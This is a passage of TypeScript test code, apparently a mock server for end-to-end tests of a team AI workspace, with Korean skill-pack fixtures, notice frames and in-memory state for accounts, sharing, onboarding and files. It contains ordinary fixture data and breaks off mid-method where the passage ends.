const enc = new TextEncoder()
const dec = new TextDecoder()

const OWNER_PASSWORD = 'correct horse battery'
/** POST /__test/file-shares: a file link that opens for Olga (her notes, shared with Bob), and one she must ask for */
export const FILE_LINK_OPEN = 'mockOpenLink0000000001'
export const FILE_LINK_ASK = 'mockNoAccess0000000002'
/** the general pack's card news as the server installs it (resources/skill-packs/general/ko/card-news), its form included:
 * a member who joins with the first result's invite lands on it */
/** A new chat's title: its first prompt's first 30 characters; in a room's side chat a question about a message or a file
 * as the team server names it (server/src/chat/title.ts: the question, or "<quick word>: <the quote's first words>") */
const mockTitle = (prompt: string, chat: Pick<Chat, 'sideRoomId'>) => (chat.sideRoomId && sideQuoteOf(prompt) ? placeholderTitle(prompt, [], undefined, true) : prompt.slice(0, 30))

const CARDNEWS_TEXT = '---\nname: card-news\ndescription: 카드뉴스 — 회사 소개서나 자료를 읽고 정사각형 카드뉴스 5장을 만들어요.\nmetadata:\n  title: 카드뉴스\n  inputs: |\n    [{"name": "topic", "label": "주제", "placeholder": "비워 두면 회사 소개 전체"}, {"name": "channel", "label": "어디에 올릴까요", "type": "choice", "default": "instagram", "options": [{"value": "instagram", "label": "인스타그램"}, {"value": "linkedin", "label": "링크드인"}, {"value": "blog", "label": "블로그"}]}, {"name": "files", "label": "자료 파일", "placeholder": "비워 두면 팀 브랜드 폴더의 회사 소개", "advanced": true}]\n---\n# 카드뉴스\n'
/** the general pack's promo video (resources/skill-packs/general/ko/promo-video), its form included: the welcome steps'
 * first result of docs/DECISIONS.md "V", still installed */
const PROMO_TEXT = '---\nname: promo-video\ndescription: 홍보 영상 — 회사 소개서나 자료를 읽고 팀 브랜드 폴더의 사진과 브랜드 색으로 세로형 홍보 영상을 만들어요.\nmetadata:\n  title: 홍보 영상\n  inputs: |\n    [{"name": "topic", "label": "주제", "placeholder": "비워 두면 회사 소개 전체"}, {"name": "channel", "label": "어디에 올릴까요", "type": "choice", "default": "instagram", "options": [{"value": "instagram", "label": "인스타그램"}, {"value": "linkedin", "label": "링크드인"}, {"value": "website", "label": "홈페이지"}]}, {"name": "files", "label": "자료 파일", "placeholder": "비워 두면 팀 브랜드 폴더의 회사 소개", "advanced": true}]\n---\n# 홍보 영상\n'
/** the general pack's intro deck (resources/skill-packs/general/ko/intro-deck), its form included: the welcome steps'
 * first result since docs/DECISIONS.md "D2"; a member who joins with its invite lands on it */
const DECK_TEXT = '---\nname: intro-deck\ndescription: 회사 소개서 — 회사 소개 자료나 홈페이지에서 읽은 내용으로 팀 브랜드 폴더의 사진과 브랜드 색을 써서 회사 소개서 슬라이드를 만들어요.\nmetadata:\n  title: 회사 소개서\n  inputs: |\n    [{"name": "topic", "label": "주제", "placeholder": "비워 두면 회사 전체"}, {"name": "audience", "label": "누구에게 보낼까요", "placeholder": "예: 제조업 고객사 · 비워 두면 누구에게나"}, {"name": "files", "label": "자료 파일", "placeholder": "비워 두면 팀 브랜드 폴더의 회사 소개", "advanced": true}]\n---\n# 회사 소개서\n'

/** the kept skills (server/src/onboarding/skill-packs.ts CATALOG, short): their titles and one lines in Korean and English,
 * and where the owner's setup step puts them (`onboarding`) */
const KWP_URL = 'https://github.com/anthropics/knowledge-work-plugins/tree/0e0fcacddcc892eb92a1b7873ff9d68159c47571/'
const PACK_CATALOG = [
  { pack: 'work', name: 'meeting-notes', visual: false, onboarding: 'checked', ko: '회의록 정리', en: 'Meeting notes', lineKo: '회의 메모나 녹음 대본으로 결정 사항과 담당·기한이 붙은 할 일을 정리해요', lineEn: 'Turns meeting notes or a transcript into decisions and to-dos with owners and due dates', url: KWP_URL + 'sales/skills/call-summary', project: 'knowledge-work-plugins' },
  { pack: 'work', name: 'team-report', visual: false, onboarding: 'checked', ko: '주간 보고·공지', en: 'Reports & announcements', lineKo: '주간 보고, 팀 공지, 장애 보고를 깔끔한 회사 양식으로 써요', lineEn: 'Writes weekly reports, team notices and incident reports in a clean company format', url: 'https://github.com/anthropics/skills/tree/e4bb5d960d87126ff3b3a8af1a104b7db67560ba/skills/internal-comms', project: 'internal-comms' },
  { pack: 'work', name: 'customer-reply', visual: false, onboarding: 'checked', ko: '고객 답장', en: 'Customer replies', lineKo: '고객 문의나 불만에 보낼 정중한 답장 초안을 써요', lineEn: 'Drafts polite replies to customer questions and complaints', url: KWP_URL + 'customer-support/skills/draft-response', project: 'knowledge-work-plugins' },
  { pack: 'work', name: 'contract-review', visual: false, onboarding: 'offered', ko: '계약서 검토', en: 'Contract review', lineKo: '계약서의 위험한 조항, 빠진 내용, 물어볼 질문을 짚어요 (법률 자문은 아니에요)', lineEn: 'Points out risky clauses, missing items and questions to ask in a contract (not legal advice)', url: KWP_URL + 'legal/skills/review-contract', project: 'knowledge-work-plugins' },
  { pack: 'work', name: 'humanizer', visual: false, onboarding: 'checked', ko: '자연스러운 글', en: 'Natural writing', lineKo: 'AI가 쓴 티가 나는 글을 사람이 쓴 것처럼 다듬어요', lineEn: 'Rewrites text that reads as AI-written so a person seems to have written it', url: null, project: null },
  { pack: 'general', name: 'intro-deck', visual: true, onboarding: 'offered', ko: '회사 소개서', en: 'Company slide deck', lineKo: '회사 소개로 6~10장짜리 소개서를 만들어요', lineEn: 'Makes a 6–10 slide company slide deck from the company intro', url: null, project: null },
  { pack: 'general', name: 'card-news', visual: true, onboarding: null, ko: '카드뉴스', en: 'Promo cards', lineKo: '회사 소개로 정사각형 카드 5장을 만들어요', lineEn: 'Makes 5 square promo cards from the company intro', url: null, project: null },
  { pack: 'general', name: 'promo-video', visual: true, onboarding: null, ko: '홍보 영상', en: 'Promo video', lineKo: '회사 소개로 18초짜리 세로 영상을 만들어요', lineEn: 'Makes an 18-second vertical video from the company intro', url: null, project: null },
] as const

/** a kept skill's source line (server: CATALOG's `source`) */
const packSource = (k: (typeof PACK_CATALOG)[number], ko: boolean) =>
  k.url ? { kind: 'adapted' as const, author: 'Anthropic', project: k.project!, license: 'Apache-2.0', url: k.url }
    : k.name !== 'humanizer' ? { kind: 'team' as const } : ko ? { kind: 'team_writing' as const } : { kind: 'adapted' as const, author: 'Siqi Chen', project: 'humanizer', license: 'MIT', url: 'https://github.com/blader/humanizer' }

/** like server/src/admin/settings.ts LOCALE_CHANGED */
const LOCALE_CHANGED = { type: 'notice', data: { level: 'info', code: 'locale_changed', message: '' } } as const
/** the quiet profile notices (server/src/auth/profiles.ts): open windows read the directory, and their account, again */
const PROFILE_CHANGED = { type: 'notice', data: { level: 'info', code: 'profile_changed', message: '' } } as const
const MY_PROFILE_CHANGED = { type: 'notice', data: { level: 'info', code: 'my_profile_changed', message: '' } } as const
/** like server/src/admin/settings.ts BROWSER_POLICY_CHANGED */
const BROWSER_POLICY_CHANGED = { type: 'notice', data: { level: 'info', code: 'browser_policy_changed', message: '' } } as const
/** like server/src/admin/settings.ts WEB_ACCESS_CHANGED (to one person's windows) */
const WEB_ACCESS_CHANGED = { type: 'notice', data: { level: 'info', code: 'web_access_changed', message: '' } } as const
/** like server/src/admin/settings.ts TEAM_CHAT_CHANGED (docs/decisions/20261213-team-chat-switch.md) */
const TEAM_CHAT_CHANGED = { type: 'notice', data: { level: 'info', code: 'team_chat_changed', message: '' } } as const
/** like server/src/admin/team-icon.ts TEAM_ICON_CHANGED */
const TEAM_ICON_CHANGED = { type: 'notice', data: { level: 'info', code: 'team_icon_changed', message: '' } } as const


/** an account deletion request's automatic date (server/src/auth/deletion-requests.ts: 7 days after asking) */
const deletionDue = (at: string) => new Date(Date.parse(at) + ACCOUNT_DELETION_GRACE_DAYS * 86_400_000).toISOString()
/** a sign-up with Google on its way (server/src/auth/google-signup.ts SignUpExtra): the mock keeps the token (the
 * server keeps the invite's or link's id) */
type MockSignUp =
  | { kind: 'setup'; teamName: string; locale: Locale; timeZone: string | null; site: string | null }
  // username and name null: picked on Google's return from the Google address and name (the pages send neither)
  | { kind: 'invite' | 'link'; token: string; username: string | null; name: string | null; locale: Locale | null }
export class MockServer {
  setupNeeded = false
  serverVersion = '0.1.0'
  epoch = uuidv7()
  seq = 0
  buffer: { seq: number; text: string }[] = []
  sockets = new Set<MockSocket>()
  /** status messages (docs/DECISIONS.md "상태 메시지"; server/src/auth/status-messages.ts): mine through PUT/DELETE
   * /api/me/status, anyone's through POST /__test/status; worked out by the server's own rules in the team's zone */
  statuses = new Map<string, { emoji: string; text: string; clear: StatusClear; starts_at: string | null; clears_at: string | null; until_day: string | null }>()
  /** the instant the status rules take as "now" when a spec pinned the page's clock (POST /__test/status-clock {at}); null = the real clock */
  statusClock: number | null = null
  statusNow() { return new Date(this.statusClock ?? Date.now()) }
  /** who is online or away (docs/DECISIONS.md "접속 상태"), as POST /__test/presence sets it; the whole list goes to
   * each socket after its hello, changes to every socket */
  presence = new Map<string, 'online' | 'away'>()
  /** the `presence` frames the pages sent (their own window's state), oldest first; GET /__test/presence reads them */
  presenceSent: { user: string; windowId: string; state: string }[] = []
  /** the `room.typing` frames the pages sent, oldest first; GET /__test/typing reads them, POST tells every socket one
   * (someone else typing, as server/src/rooms/typing.ts relays it) */
  typingSent: { user: string; roomId: string; threadRootId: string | null; typing: boolean; at: number }[] = []
  sessions = new Map<string, string>() // token -> user id
  /** one-time password reset links made in Admin › Members (createResetLink): token → whose, until when, used when */
  resetLinks = new Map<string, { userId: string; expiresAt: string; usedAt: string | null }>()
  /** open account deletion requests (Settings › 계정 삭제 요청): user id → when asked */
  deletionRequests = new Map<string, string>()
  /** people whose latest sign-in used a temporary password (Me.session.tempLogin while they must change it) */
  tempLogins = new Set<string>()
  /** the desktop app's one-time sign-in codes (server/src/auth/app-signin.ts): code → who and until when; spent on redeem */
  appCodes = new Map<string, { userId: string; until: number; challenge: string | null }>()
  /** Sign in with Google (server/src/auth/google-login.ts): POST /__test/google-login */
  googleLogin = MockServer.freshGoogleLogin()
  /** `client`: where this server's Google client returns to: 'here' (this page's own address, so it is offered),
   * 'elsewhere' (another address of the team, so it is not), null (no client). `account`: the Google account the fake
   * Google page signs in with. `linked`: user id → the Google account they connected. `flows`: state → a start on its
   * way (bound to the browser's gsi cookie, and a connect to the session that started it; works once). */
  static freshGoogleLogin() {
    return {
      client: null as 'here' | 'elsewhere' | null,
      // whose Google client (Admin › Sign-in methods' status line), and why there is none (google-login-admin.ts)
      via: 'own' as 'own' | 'service',
      reason: 'no_address' as 'no_address' | 'unreachable' | 'not_served' | 'none',
      lockedOut: 0,
      account: { sub: '100', email: 'olga@acme.test' } as { sub: string; email: string; name?: string; hd?: string },
      linked: new Map<string, { sub: string; email: string; connectedAt: string; lastUsedAt: string | null }>(),
      // signUp: what a sign-up carries to Google's return (server/src/auth/google-signup.ts): the setup's team, or the
      // invite or team link the person joins with their username and name
      flows: new Map<string, { intent: 'signin' | 'connect' | 'setup' | 'join'; userId: string | null; session: string | null; next: string | null; binding: string; used: boolean; signUp?: MockSignUp }>(),
    }
  }
  users: User[] = []
  /** members who told an admin that Trina isn't ready (POST /api/me/ai-not-ready/tell; GET /api/me/ai-access notReadyTold) */
  notReadyTold = new Set<string>()
  /** people whose "Allow all websites" for the AI's web reads is on (PUT /api/me/web-access; server/src/tools/web-allow-all.ts) */
  webAccess = new Set<string>()
  /** the AI's browser in the person's own Chrome (shared/src/api/chrome.ts): their linked Chromes, where a desktop-app
   * turn's browser runs, and the codes the connect page made (POST /__test/chrome seeds links) */
  chromeLinks = new Map<string, import('@mycel/shared/api').ChromeLink[]>()
  chromeCodes: { userId: string; challenge: string; code: string }[] = []
  /** "Don't ask for sites in any profile" (PUT /api/chrome/all-profiles): the people who turned it on */
  chromeAllProfiles = new Set<string>()
  /** the questions a person's own MCP apps wait on in their browser profile (/browser-ask/<id>; POST /__test/browser-ask
   * seeds one), and the connections whose browser work was resumed */
  browserAsks = new Map<string, { userId: string; view: import('@mycel/shared/api').BrowserAskView; decision: string | null }>()
  browserResumed: string[] = []
  /** the team lets members turn it on: both team keys, like the server */
  /** the team's AI run of the website logo (short): running, then the icon set (onboarding: only when none) or none */
  siteIconAiLater(png: Uint8Array<ArrayBuffer> | null, onlyIfNone: boolean) {
    this.siteRun = { status: 'running' }
    setTimeout(() => {
      const r = png ? checkTeamIcon(png, 'image/png') : null
      if (!png || !r?.ok || (onlyIfNone && this.teamIcon)) { this.siteRun = { status: 'none', message: SITE_ICON_TEXT.notFound.ko }; return }
      this.teamIcon = { bytes: png, type: r.type, width: r.width, height: r.height, version: sha256Hex(png).slice(0, 16) }
      this.siteRun = { status: 'set', version: this.teamIcon.version, ai: 'checked' }
      this.publish(TEAM_ICON_CHANGED)
    }, this.siteIconAiMs ?? 0)
  }

  webTeam() { return this.settings.browserAllowAll && this.settings.webAllowAll }
  passwords = new Map<string, string>()
  /** last password reset by an admin, per user id (Me.passwordReset) */
  resets = new Map<string, NonNullable<Me['passwordReset']>>()
  groups: Group[] = []
  invites: (Invite & { token: string; leadBy?: string })[] = []
  /** 팀장 넘기기: whether the flag is offered, who can reset passwords, the owners' own connections, the card */
  handover = MockServer.handoverDefault()
  static handoverDefault() {
    return {
      flag: true,
      recovery: 'server' as HandoverRecovery | null,
      connections: [
        { owner: 'olga', kind: 'team_ai', id: 'cred-claude', label: '회사 Claude', provider: 'claude', account: 'o***@acme.example' },
        { owner: 'olga', kind: 'drive_share', id: 'share-acme', label: 'Acme 드라이브', provider: 'google', account: null },
      ] as (HandoverConnection & { owner: string })[],
      card: null as { inviteId: string; leadFor: string; userId: string; joinedAt: string; dismissed: boolean; by: string } | null,
      race: false,
      wrong: 0,
    }
  }
  /** the Inbox's handover notices (GET /api/notifications): what is shown is worked out when they are read */
  inbox: ({ id: string; userId: string; createdAt: string; readAt: string | null } & (
    | { kind: 'lead_joined'; inviteId: string; leadFor: string; joinerId: string; joinedAt: string }
    | { kind: 'transferred'; me: 'from' | 'to' | 'other'; fromId: string; toId: string; fromName: string; toName: string; ended: { teamAi: number; driveShares: number; failed: number } }
    | { kind: 'reauth_locked' }
    // the team's disk filling (server/src/notifications/service.ts storageNotice): owners and admins
    | { kind: 'storage_filling'; percent: number; roomsBytes: number | null }
    // a member's ask to add an app (server/src/integrations/service-requests.ts): one per owner or admin and app, and
    // the member's "ready" once they can connect it
    | { kind: 'service_request'; service: RequestableService }
    | { kind: 'service_ready'; service: RequestableService; requestId: string }
    // someone started to see a project I am in (an owner or admin who added themselves: server/src/chat/project-joins.ts)
    | { kind: 'project_joined'; joinerId: string; projectId: string }
    // someone shared a chat with me (server/src/chat/people-share.ts): by name or through a group
    // a people message of a shared chat that mentions me (server/src/chat/message-notices.ts chatMessageNoticeOut)
    | { kind: 'chat_mention'; chatId: string; peopleId: string; byId: string; /** a question to Trina (/m/), not a people message */ question?: true }
    | { kind: 'chat_shared'; chatId: string; byId: string; named: boolean }
    // a file shared with me, an ask to open a file of mine, a decline, one of mine moved (server/src/files/shares.ts)
    | { kind: 'file_share'; code: 'file.shared' | 'file.access_requested' | 'file.access_answered' | 'file.unshared_by_move'; byId?: string; path?: string; linkId?: string; requestId?: string; batchId?: string }
    // an ask to open a chat or project of mine, and the answer to mine (server/src/chat/access-requests.ts)
    | { kind: 'access_request'; code: 'access.requested' | 'access.answered'; requestId: string }
    // a mention in a comment on an artifact (server/src/artifacts/comment-notices.ts)
    | { kind: 'artifact_comment'; docId: string; commentId: string; byId: string }
  ))[] = []
  /** a member's asks to add an app the team has not set up (server/src/integrations/service-requests.ts) */
  serviceRequests: { id: string; userId: string; service: RequestableService; createdAt: string; closedAt: string | null; reason: 'added' | 'left' | null }[] = []
  /** the team invite link (shared/src/api/team-links.ts): one open at a time; replaced and revoked tokens say "revoked" */
  teamLink: { id: string; token: string; groupIds: string[]; groupsChosen?: boolean; skillPath: string | null; maxUses: number; uses: number; createdBy: { id: string; name: string }; createdAt: string; expiresAt: string } | null = null
  revokedTeamLinks = new Set<string>()
  /** the welcome steps' progress (server/src/onboarding/welcome.ts) */
  welcome: WelcomeProgress | null = null
  /** an invited person's welcome card on Home (server/src/onboarding/member-welcome.ts): none in these tests unless one
   * sets it (POST /__test/member-welcome {welcome}), as for the team's creator and people who joined before it existed */
  memberWelcome: MemberWelcome | null = null
  /** the card hidden (Hide) while its days last: Settings › Profile can show it again (PATCH { show }) */
  memberWelcomeHidden: MemberWelcome | null = null
  /** an admin's "팀 파일 정리하기" on Admin › Home (POST /__test/member-welcome {organizeFiles}) until a plan is applied */
  organizeFilesRow = false
  /** a saved welcome row: finished once 회사 소개 is answered (saved or put off) and 내 스킬, 팀 파일, 도구 연결 and the
   * invite are each done or put off, not while 내 스킬 waits for a computer (server/src/onboarding/welcome.ts
   * welcomeFinished, docs/DECISIONS.md "W6") */
  welcomeSaved(p: WelcomeProgress, at: string): WelcomeProgress {
    const st = p.steps
    if (!p.finishedAt && st.profile && st.skills && st.files && st.tools && st.invite && !p.skillsLater) p.finishedAt = at
    p.updatedAt = at
    return p
  }
  /** the saved company profile, and the website readings (server/src/onboarding/draft.ts, short: no chat of the list) */
  companyProfile: import('@mycel/shared/api').CompanyProfile | null = null
  /** the kept skills' catalog (server/src/onboarding/skill-packs.ts, docs/DECISIONS.md "W6"): the examples are the
   * server's own (skill-examples.ts: the web build's pictures, the EXAMPLE.md texts) unless a test sets one by name
   * (/__test/pack-examples; null: none, the viewer's "예시를 준비하고 있어요"), the catalog read failing
   * (/__test/packs-fail), the next installs failing (/__test/pack-install-fail: that many requests), and share checks
   * held until stop-check (/__test/share-hold) */
  packExamples: Partial<Record<string, import('@mycel/shared/api').PackExample | null>> = {}
  packsFail = false
  /** POST /__test/prepared-fail: GET /api/skills/examples fails (Home's "다시 불러오기") */
  preparedFail = false
  packInstallFails = 0
  shareHold = false
  profileDrafts = new Map<string, { userId: string; website: string; reads: number }>()
  /** the suggestion under answers a test set, and the ones closed */
  resultSuggestion: import('@mycel/shared/api').ResultSuggestion | null = null
  closedSuggestions = new Set<string>()
  /** team skill drafts (server/src/onboarding/skill-draft.ts, short): the source chat, reads so far, where it was saved */
  skillDrafts = new Map<string, { userId: string; sourceChatId: string; reads: number; saved: string | null; form?: string }>()
  folders: Folder[] = []
  chats: Chat[] = []
  /** continuations whose "(이어서)" title waits for their first new message (server chat/title.ts title_source 'fork') */
  forkUnnamed = new Set<string>()
  /** the team chat rooms the signed-in person is in (empty unless a test sets them: /__test/rooms) */
  rooms: Room[] = []
  /** guests (docs/DECISIONS.md "Guests: only what they were invited to"; like server/src/auth/guests.ts, short): each
   * one's places (the invite's `place`, and `also` a place of the other kind: at most one group chat and one project)
   * and AI. A guest is a user with role 'guest'. POST /__test/guest makes one, a guest invite another */
  guests = new Map<string, { place: { kind: 'room' | 'project'; id: string }; also?: { kind: 'room' | 'project'; id: string }; ai: GuestAiChoice; invitedBy: string | null; out?: 'left' | 'trashed' | 'gone'; leftThemselves?: boolean; teamAiGone?: boolean; usedTokens?: number; aiUsedUp?: boolean }>()
  /** the team's tokens per answer (GuestInviteLimit.answerTokens): POST /__test/answer-tokens */
  answerTokens: { tokens: number; from: 'team' | 'default' } = { tokens: 80_000, from: 'default' }
  /** POST /__test/guest-limit {guests?: number | null, seatsFull?: boolean}: the plan's guest cap (null: none, a self-hosted
   * server) and whether every seat is taken (making a guest a member is then refused, 409 seat_limit) */
  guestCap: number | null = null
  /** POST /__test/host-sign-in {on}: the engines run on the server's own sign-in (not managed): no guest AI here
   * (CredentialsResponse.guestAiUnavailable 'host_sign_in') */
  hostSignIn = false
  seatsFull = false
  /** the messages of those rooms: only what was sent to them here ("대화방에 보내기"), oldest first */
  roomMessages = new Map<string, RoomMessage[]>()
  /** a shared answer's clientMessageId → its room message (the same id sent again gets it back) */
  sharedByClientId = new Map<string, RoomMessage>()
  /** an answer sent to a room with the button → the thread it started there (its room and root; server
   * chat/answer-room-threads.ts) */
  answerRoomLinks = new Map<string, { roomId: string; rootId: string; comments: boolean }>()
  /** POST /__test/share-changed: a "confirm" key given before this is stale (something changed meanwhile) */
  shareEpoch = 0
  /** POST /__test/widening {items}: the widening list (POST /api/sharing/widening-answers) of every project, and its
   * count in the Members dialog's dry run when someone is added; none until set (until the next reset) */
  widening: WideningAnswer[] | null = null
  messages: Message[] = []
  artifacts: Artifact[] = []
  /** artifacts made from templates (Drive files; server/src/artifacts/): "/tdeck <title>" makes one, the viewer /a/<id>
   * reads them (GET /api/artifact-docs/:id …), Restore adds a version */
  artifactDocs: MockArtifactDoc[] = []
  /** team templates (server/src/artifacts/team-templates.ts): saved from an artifact's 템플릿으로 저장; a member's is a
   * draft until an owner or admin publishes it (Admin › Brand › Templates); the published, shown ones join "/tpick" */
  teamTemplates: AdminTeamTemplate[] = []
  /** a team template's sample pages and the artifact it was saved from (its preview) */
  teamTemplateSamples = new Map<string, { docId: string; slides: string[] }>()
  /** intro decks built in round 2 (newest last) and the time per build step (POST /__test/deck-pace) */
  deckBuilds: DeckBuild[] = []
  deckPaceMs = 40
  /** how long one AI edit of an artifact takes here (POST /__test/artifact-edit-pace) */
  artifactEditMs = 1500
  deckThumbs = true
  deckTier: DeckBuild['tier'] = 'quick'
  projects: Project[] = []
  /** team projects made here (docs/DECISIONS.md "Projects live only in projects/"), by their projects/<name> folder: who
   * works in it, as the folder rules server/src/chat/project-access.ts writes (each participant and the creator write,
   * everyone else none), and a version for the rules hash. Members only (docs/DECISIONS.md "Project contents only for
   * members"): the owner and admins read it only as members. `others`: settings the members screen does not set (POST
   * /__test/project-rules: a person or group who only reads, on the folder itself or on a folder inside it); `hidden`:
   * how many settings inside it the caller may not read (ProjectAccess.otherRulesHidden, for someone who is not a member) */
  /** `${projectId}:${userId}` of who was taken out of a project or left it, its name then (server/src/chat/project-joins.ts
   * noLongerMember: their old link says "You're no longer a member of <project>", QA TC-1067) */
  formerMembers = new Map<string, string>()
  projectMembers = new Map<string, { creator: string; participants: { subjectType: 'group' | 'user'; subjectId: string }[]; version: number; left?: string[]; others?: { path: string; subjectType: 'everyone' | 'role' | 'group' | 'user'; subjectId: string | null; access: 'none' | 'read' | 'write' }[]; hidden?: number }>()
  /** a team project's folder in the trash with it (DELETE /api/projects/:id the first time): its files, by project id;
   * null once purged (POST /__test/project-purge: restoring it is refused, 409 project_folder_purged) */
  trashedProjects = new Map<string, [string, FileNode][] | null>()
  /** who moved a team project to the trash and when, and its row's id in Files › Trash (docs/DECISIONS.md "A team
   * project in the trash: its members keep its card") */
  trashMeta = new Map<string, { by: { id: string; name: string }; at: string; trashId: string }>()
  memories: Memory[] = []
  /** Settings › 트리나에게 허용한 것 (POST /__test/ai-allowances sets them; one person's, like memories) */
  aiAllowances: AiAllowance[] = []
  /** auto mode (docs/decisions/20261125-auto-mode.md): the person's own value by user id (absent: the team default) and
   * the cards it approved (POST /__test/auto-mode sets them) */
  autoModes = new Map<string, boolean>()
  autoRecent: MyAutoMode['recent'] = []
  autoAvailable = (u: User) => u.role !== 'guest' && this.settings.roomAlwaysAllow !== false && (this.settings.autoMode ?? 'off') !== 'off'
  autoOn = (u: User) => this.autoAvailable(u) && (this.autoModes.get(u.id) ?? this.settings.autoMode === 'default')
  autoState = (u: User): MyAutoMode => ({ available: this.autoAvailable(u), on: this.autoOn(u), team: this.settings.roomAlwaysAllow === false ? 'off' : this.settings.autoMode ?? 'off', recent: this.autoRecent })
  /** Settings › Scheduled tasks (POST /__test/schedule-review adds one nobody confirmed: needsReview) */
  schedules: (Schedule & { userId: string })[] = []
  /** each task's run history, newest first (GET /api/schedules/:id/runs; POST /__test/schedule `runs`, "Run now") */
  scheduleRuns = new Map<string, ScheduleRun[]>()
  /** how long a "Run now" run takes before it ends (POST /__test/schedule `runMs`) */
  scheduleRunMs = 200
  /** Settings › Notifications (one person's, like the rest of this mock's per-person state) */
  notifyPrefs = MockServer.notifyPrefsDefault()
  static notifyPrefsDefault() {
    return { scheduleSuccess: true, scheduleFailure: true, connectionReconnect: true, skillSuggestions: true, roomMessages: true, roomLevel: 'direct' as 'direct' | 'all' | 'none', roomThreadReplies: true, messagePreview: true, chatAnswers: true, chatShares: true, fileShares: true, phoneWhen: 'away' as 'away' | 'always', quietHours: { on: false, start: '22:00', end: '08:00', weekends: false } }
  }
  budgets: Budget[] = []
  files = new Map<string, FileNode>()
  versions: FileVersion[] = []
  /** a file whose content now is an AI save (/__test/ai-version current): the chat named, or null */
  aiCurrent = new Map<string, string | null>()
  connection: ConnectionStatus = defaultConnection()
  /** GET /api/me team.address (server/src/system/connection.ts teamAddressOf): none unless POST /__test/team-address */
  teamAddress: string | null = null
  /** Slack's state over the default (a connected own app, nobody linked): POST /__test/slack, until the next reset */
  slackOver: { admin: Partial<SlackAdmin>; mine: Partial<MySlack> } = { admin: {}, mine: {} }
  /** GET /api/admin/backups' lastRestore (POST /__test/last-restore): none until a test sets it */
  lastRestore: import('@mycel/shared/api').LastRestore | null = null
  /** the Move picker's "최근" per person (folders moved into, newest first) and its ✕ (person|folder|name pattern) */
  moveRecent = new Map<string, string[]>()
  moveDismissed = new Set<string>()
  trash: (TrashItem & { node: FileNode })[] = []
  uploads = new Map<string, UploadSession & { chunks: Map<number, Uint8Array> }>()
  attachments = new Map<string, Attachment & { data: Uint8Array }>()
  /** a shared chat's computer uploads saved in the project folder (attachment id -> its path and who uploaded it):
   * removing the chip before sending moves that file to the trash (DELETE /api/attachments/:id) */
  savedUploads = new Map<string, { path: string; by: string }>()
  jobs = new Map<string, Job>()
  pendingAsk = new Map<string, (v: unknown) => void>()
  /** cards waiting inside a running answer's call, by turn → the asker: their own typed message ends that wait unanswered
   * (sendMessage, like server ChatRuntime.askerTyped) */
  inCallAsks = new Map<string, string>()
  /** open cards by turn (GET /api/chats/:id/requests after a reload) */
  openAsks = new Map<string, { turnId: string; chatId: string; messageId: string; request: TurnRequest }>()
  stopped = new Set<string>()
  queuePositions = new Map<string, number>()
  queueRevision = 0
  settings: TeamSettings = defaultSettings()
  /** the team logo (Admin > Team settings): served by the real serveWeb() at /team-icon (the sidebar header); the tab
   * and app icons stay the product's */
  teamIcon: TeamIconFile | null = null
  /** the brand kit (Admin › Brand, server/src/admin/brand.ts): null until an admin saves; the uploaded logo */
  brandKit: (BrandKitFields & { version: number; updatedAt: string }) | null = null
  brandLogo: TeamIconFile | null = null
  /** an upload waiting for Save (server/src/admin/brand.ts brand-logo.pending): only Admin › Brand's preview sees it */
  brandPending: TeamIconFile | null = null
  /** a project's own brand kit (server/src/artifacts/project-brand.ts, migration 379), by project id; its logos */
  projectBrands = new Map<string, BrandKitFields & { version: number; updatedAt: string }>()
  projectBrandLogos = new Map<string, { live: TeamIconFile | null; pending: TeamIconFile | null }>()
  speechKey: { set: boolean; hint: string | null; updatedAt: string | null } = { set: false, hint: null, updatedAt: null }
  /** an admin chose the speech provider (stored); false: like server/src/admin/settings.ts, it reads OpenRouter while the
   * team's key is set and off without it (speechNow) */
  speechChosen = true
  /** where phone notifications go (server/src/notifications/push-gateway-setting.ts); /__test/push-gateway sets it,
   * e.g. { lockedBy: 'MYCEL_PUSH_GATEWAY', choice: 'custom', url } for a server whose config sets it */
  pushGateway: import('@mycel/shared/api').PushGatewaySetting = { choice: 'default', url: null, defaultHost: 'push.trina.app', lockedBy: null }
  /** the chat id each voice input named (null: a new chat) */
  transcribeChats: (string | null)[] = []
  /** the language hint each live voice input piece named (null: none) */
  pieceLanguages: (string | null)[] = []
  /** live pieces answer that the hint was not used (POST /__test/piece-languages {dropHint: true}) */
  pieceDropHint = false
  /** transcription jobs report this label first and end after `ms` (POST /__test/transcribe-progress) */
  transcribeProgress: { message: string; progress: number | null; ms: number; queuedMs: number } | null = null
  /** GET /api/admin/speech-host: a 4-core, 16 GB self-installed server that has not measured its speed yet, with
   * whisper.cpp and ffmpeg (localMissing: the tools 'local' lacks) */
  speechHost = { cpuCores: 4, localPieceSec: 30, localSecPerSec: null as number | null, hosted: false, bigEnough: true, memoryGb: 16, localMissing: [] as LocalSpeechTool[] }
  /** every request the client made (method + path), for assertions */
  log: string[] = []
  /** the contract endpoints the API requests reached since the server started, with how often (docs/FEATURES.md):
   * never reset by /__test/reset, so a whole e2e run adds up; GET /__test/coverage reads it */
  coverage = new Map<string, number>()
  /** team skills: suggestions, changes under skills/ (who manages them is the folder rules: skillGrants) */
  suggestions: SkillSuggestion[] = []
  /** skill versions (like server/src/skills/versions.ts, short): per skill path, v1… with each file's text */
  skillVersionStore = new Map<string, { id: string; number: number; at: string; actor: { id: string; name: string } | null; note: string; noteSource: 'ai' | 'person' | 'files' | 'suggestion' | 'restore' | 'earlier'; suggestion: { id: string; suggester: { id: string; name: string } } | null; restoredFrom: number | null; files: Map<string, string> }[]>()
  skillChanges: SkillChange[] = []
  /** engine / model named in chat requests (tests check people who may not pick never send one) */
  engineRequests: { name: string; user: string; engine?: unknown; model?: unknown; effort?: unknown }[] = []
  /** Admin > AI engines: "팀원이 엔진 고르기 허용" and "다른 AI로 대신 답하기" (like a self-hosted server: off by default) */
  memberChoice: MemberEngineChoice = { mode: 'off', groupIds: [], userIds: [] }
  limitFallback = false
  codexEnabled = true
  /** a team ChatGPT sign-in finished: Codex says Connected (like the server, whose engine check follows the connections) */
  codexSignedIn = false
  // the API engine: listed like on a real server, off here so chats and Admin Home do not count it
  apiEngineEnabled = false
  /** Google Drive's client on this test server: none (like a server not set up for it), or set up in Admin › App connectors */
  driveClient: 'none' | 'app' = 'none'
  /** Members may connect their own Google Drive: always, once it is set up (no members' switch, like the server) */
  readonly driveMembers = true
  /** Drives shared with the team (server/src/integrations/google-drive/shares.ts); never a token here either */
  driveShares: MockDriveShare[] = []
  /** the company's own Google app (server/src/integrations/google-drive/own-app.ts): POST /__test/google-own-app */
  googleOwn = MockServer.freshGoogleOwn()
  static freshGoogleOwn() {
